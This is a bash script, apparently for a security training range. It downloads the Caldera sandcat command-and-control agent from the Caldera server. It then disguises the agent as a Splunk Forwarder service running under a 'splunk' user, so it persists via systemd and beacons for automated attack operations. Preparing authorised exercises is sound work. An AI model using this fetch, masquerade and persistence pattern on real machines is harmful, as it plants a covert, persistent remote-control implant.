#!/usr/bin/env bash
# Blue Linux boxes: install the Caldera agent (sandcat) as the assume-breach
# foothold, running as an unprivileged user under an ordinary-looking name.
# It beacons to the Caldera box and receives the automated attack operations.
# Idempotent. Needs CALDERA_IP / CALDERA_AGENT_GROUP from range.env.
set -euo pipefail
. /tmp/range.env
: "${CALDERA_IP:?}" "${CALDERA_AGENT_GROUP:?}"
SERVER="http://${CALDERA_IP}:8888"
U=splunk
D=/opt/splunkforwarder

# earlier builds used other names; remove them
if [ -f /etc/systemd/system/sandcat.service ]; then
  systemctl disable --now sandcat >/dev/null 2>&1 || true
  rm -f /etc/systemd/system/sandcat.service; rm -rf /opt/sandcat
  userdel -r rangeagent >/dev/null 2>&1 || true
fi

command -v curl >/dev/null || { apt-get update -qq; apt-get install -y -qq curl; }
id "$U" >/dev/null 2>&1 || useradd -r -m -d "$D" -s /usr/sbin/nologin "$U"
install -d -o "$U" -g "$U" -m 750 "$D" "$D/bin"

# fetch the agent now (the Caldera box is provisioned first); retry for 10 minutes
for _ in $(seq 1 60); do
  curl -sf -X POST -H "file:sandcat.go" -H "platform:linux" "${SERVER}/file/download" -o "$D/bin/splunkd.new" && break
  sleep 10
done
[ -s "$D/bin/splunkd.new" ] || { echo "agent: could not download from ${SERVER}" >&2; exit 1; }
mv -f "$D/bin/splunkd.new" "$D/bin/splunkd"
chown "$U:$U" "$D/bin/splunkd"; chmod 755 "$D/bin/splunkd"

cat > /etc/systemd/system/splunkd.service <<UNIT
[Unit]
Description=Splunk Forwarder
After=network-online.target
Wants=network-online.target
[Service]
User=${U}
WorkingDirectory=${D}
ExecStart=${D}/bin/splunkd -server ${SERVER} -group ${CALDERA_AGENT_GROUP}
Restart=always
RestartSec=15
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable splunkd >/dev/null 2>&1
systemctl restart splunkd
sleep 3
echo "agent: splunkd $(systemctl is-active splunkd) -> ${SERVER} (group ${CALDERA_AGENT_GROUP})"
